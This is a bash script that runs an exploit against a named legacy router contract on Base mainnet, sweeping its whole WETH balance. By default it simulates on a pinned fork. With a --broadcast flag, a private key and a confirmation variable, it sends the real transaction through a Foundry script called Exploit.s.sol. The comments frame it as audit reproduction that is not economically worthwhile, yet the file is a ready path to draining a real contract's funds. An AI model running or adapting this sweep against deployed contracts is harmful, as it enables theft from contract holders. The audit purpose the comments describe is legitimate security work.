#!/usr/bin/env bash
# EX-211 BlazePhoenix legacy Router tokenOut whole-balance WETH sweep (Base chainId 8453).
# Default: read-only fork dry-run (NO broadcast, NO key required).
# Broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX-211 + RPC_URL + PRIVATE_KEY and --broadcast.
# This package is NO-GO on economics (net << $5); use only for audit reproduction.
set -euo pipefail
cd "$(dirname "$0")"

EXPECTED_CHAIN_ID=8453
OLD_ROUTER=0xc08Dd989c974e25185907A81394c8a4EE66b195C
WETH=0x4200000000000000000000000000000000000006
EXPECTED_WETH=76749516707846
PIN_BLOCK="${PIN_BLOCK:-74760000}"
MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; elif [[ "${1:-}" == "--dry-run" || -z "${1:-}" ]]; then MODE="dry-run"; else echo "usage: $0 [--dry-run|--broadcast]"; exit 2; fi

if [[ -z "${RPC_URL:-}" ]]; then
  if [[ "$MODE" == "dry-run" ]]; then RPC_URL="https://mainnet.base.org"; else echo "ABORT: set RPC_URL to a Base mainnet RPC." >&2; exit 1; fi
fi
abort(){ echo "ABORT: $*" >&2; exit 1; }

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "$EXPECTED_CHAIN_ID" ]] || abort "wrong chain id $CHAIN_ID (expected $EXPECTED_CHAIN_ID)"

if [[ "$MODE" == "dry-run" ]]; then
  BLOCK_ARGS=(--block "$PIN_BLOCK")
else
  BLOCK_ARGS=()
fi
BAL="$(cast call "$WETH" 'balanceOf(address)(uint256)' "$OLD_ROUTER" --rpc-url "$RPC_URL" "${BLOCK_ARGS[@]}" | awk '{print $1}')"
VER="$(cast call "$OLD_ROUTER" 'VERSION()(string)' --rpc-url "$RPC_URL" "${BLOCK_ARGS[@]}" | tr -d '"')"
echo "chain=$CHAIN_ID pin=$PIN_BLOCK router_WETH=$BAL VERSION=$VER"
[[ "$BAL" == "$EXPECTED_WETH" ]] || abort "router WETH balance $BAL != expected $EXPECTED_WETH (already swept/state changed)"
[[ "$VER" == "1.0.0" ]] || abort "router VERSION $VER != 1.0.0"

if [[ "$MODE" == "dry-run" ]]; then
  echo "=== EX-211 DRY RUN (simulation only; no tx broadcast) pin=$PIN_BLOCK ==="
  DRY_RUN=true forge script script/Exploit.s.sol:ExploitScript --fork-url "$RPC_URL" --fork-block-number "$PIN_BLOCK" -vv
  echo "=== EX-211 DRY RUN COMPLETE: no transaction signed or broadcast ==="
else
  [[ "${CONFIRM_BROADCAST:-}" == "YES_BROADCAST_EX-211" ]] || abort "set CONFIRM_BROADCAST=YES_BROADCAST_EX-211 to authorize broadcast"
  [[ -n "${PRIVATE_KEY:-}" ]] || abort "PRIVATE_KEY env required for broadcast (never put it in a file)"
  echo "=== EX-211 BROADCAST chain=$CHAIN_ID (NO-GO economics; audit reproduction only) ==="
  DRY_RUN=false forge script script/Exploit.s.sol:ExploitScript --rpc-url "$RPC_URL" --broadcast -vv
fi
